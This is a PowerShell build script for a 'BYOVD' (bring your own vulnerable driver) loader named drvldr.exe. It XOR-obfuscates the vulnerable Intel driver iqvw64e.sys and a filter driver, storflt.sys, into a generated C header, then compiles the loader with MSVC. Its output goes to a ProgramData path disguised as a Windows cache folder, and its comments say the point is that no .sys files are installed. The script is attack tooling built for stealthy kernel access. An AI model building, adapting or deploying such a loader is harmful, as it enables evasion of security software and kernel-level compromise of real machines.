# Build the user-mode BYOVD loader (drvldr.exe) for Windows.
# Embeds XOR-obfuscated iqvw64e.sys + storflt.sys so no .sys files are installed.
param(
    [string]$Src = 'C:\ProgramData\Microsoft\Windows\CacheData\src\loader.cpp',
    [string]$Out = 'C:\ProgramData\Microsoft\Windows\CacheData\drvldr.exe',
    [string]$FilterSys = '',
    [string]$VulnSys = '',
    [ValidateSet('x64', 'arm64')][string]$Arch = 'x64'
)
$ErrorActionPreference = 'Stop'
$vswhere = 'C:\Program Files (x86)\Microsoft Visual Studio\Installer\vswhere.exe'
if ($Arch -eq 'x64') {
    $req = 'Microsoft.VisualStudio.Component.VC.Tools.x86.x64'
    $vsArch = 'x64'
} else {
    $req = 'Microsoft.VisualStudio.Component.VC.Tools.ARM64'
    $vsArch = 'arm64'
}
$vsPath = & $vswhere -latest -products * -requires $req -property installationPath | Select-Object -First 1
if (-not $vsPath) { throw ('VS ' + $Arch + ' C++ tools not found') }
$devcmd = Join-Path $vsPath 'Common7\Tools\VsDevCmd.bat'
$objDir = Split-Path -Parent $Out
if (-not (Test-Path -LiteralPath $objDir)) { New-Item -ItemType Directory -Force -Path $objDir | Out-Null }
$obj = [IO.Path]::ChangeExtension($Out, '.obj')
if (Test-Path -LiteralPath $Out) { Remove-Item -Force -LiteralPath $Out }
if (-not $VulnSys) { $VulnSys = Join-Path (Split-Path -Parent $Src) 'iqvw64e.sys' }
if (-not $FilterSys) { throw 'FilterSys path is required for embedded filter image' }
foreach ($p in @($Src, $VulnSys, $FilterSys)) { if (-not (Test-Path -LiteralPath $p)) { throw "missing input: $p" } }
$genDir = Join-Path $objDir 'generated'
if (-not (Test-Path -LiteralPath $genDir)) { New-Item -ItemType Directory -Force -Path $genDir | Out-Null }
function Write-Blob([string]$name, [byte[]]$bytes) {
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.Append('static const unsigned char ' + $name + '[] = {')
    for ($i = 0; $i -lt $bytes.Length; $i++) {
        if ($i -gt 0) { [void]$sb.Append(',') }
        if ($i % 24 -eq 0) { [void]$sb.Append("`n  ") }
        $k = (0x5A + $i * 0x9D) -band 0xFF
        [void]$sb.Append(('0x{0:X2}' -f ($bytes[$i] -bxor $k)))
    }
    [void]$sb.Append("`n};`n")
    [void]$sb.Append('static const unsigned int ' + $name + 'Size = ' + $bytes.Length + ';' + "`n")
    return $sb.ToString()
}
$vbytes = [IO.File]::ReadAllBytes($VulnSys)
$fbytes = [IO.File]::ReadAllBytes($FilterSys)
$hdr = "#pragma once`n" + (Write-Blob 'kEmbeddedVuln' $vbytes) + (Write-Blob 'kEmbeddedFilter' $fbytes)
Set-Content -LiteralPath (Join-Path $genDir 'blobs.h') -Value $hdr -Encoding ASCII
$cl = '/nologo /Brepro /O2 /W3 /EHsc /std:c++17 /DUNICODE /D_UNICODE /I"' + $genDir + '" /Fo:"' + $obj + '" /Fe:"' + $Out + '" "' + $Src + '" /link /NOLOGO /Brepro /SUBSYSTEM:CONSOLE advapi32.lib ntdll.lib'
$cmdline = 'call "' + $devcmd + '" -arch=' + $vsArch + ' -host_arch=' + $vsArch + ' -no_logo && cl ' + $cl
& cmd.exe /c $cmdline
if ($LASTEXITCODE -ne 0) { throw "cl/link failed: $LASTEXITCODE" }
if (Test-Path -LiteralPath $obj) { Remove-Item -Force -LiteralPath $obj -ErrorAction SilentlyContinue }
Write-Output ("built {0} ({1} bytes)" -f $Out, (Get-Item -LiteralPath $Out).Length)
